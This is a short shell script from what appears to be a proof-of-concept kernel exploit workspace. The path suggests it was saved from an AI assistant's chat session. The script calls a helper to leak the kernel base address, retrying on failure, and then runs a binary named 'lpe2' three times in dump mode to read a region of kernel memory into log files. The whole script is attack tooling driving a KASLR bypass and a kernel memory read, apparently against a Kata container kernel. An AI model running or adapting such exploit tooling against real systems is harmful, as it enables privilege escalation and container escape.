#!/bin/sh
cd /home/user/Doubao/chats/38460098737462530/kata-kernel-dump/poc || exit 1
B=""
for i in 1 2 3; do
  B=$(python3 getbase4.py 2>/dev/null | sed -n 's/.*BASE=\([0-9a-f]*\).*/\1/p' | tail -1)
  [ -n "$B" ] && break
done
[ -n "$B" ] || { echo "取址失败"; exit 1; }
echo "KBASE=0x$B"
for r in 1 2 3; do
  MODE=dump KBASE=0x$B DUMP_BASE=0xffffffffc0220000 DUMP_LEN=0x7c00 GAP_SKIP=0 \
    OUTFILE=$PWD/logs/prim_proxy_$r.bin bin/lpe2 > logs/prim_proxy_$r.log 2>&1
  echo "round $r rc=$? size=$(stat -c%s logs/prim_proxy_$r.bin 2>/dev/null)"
done
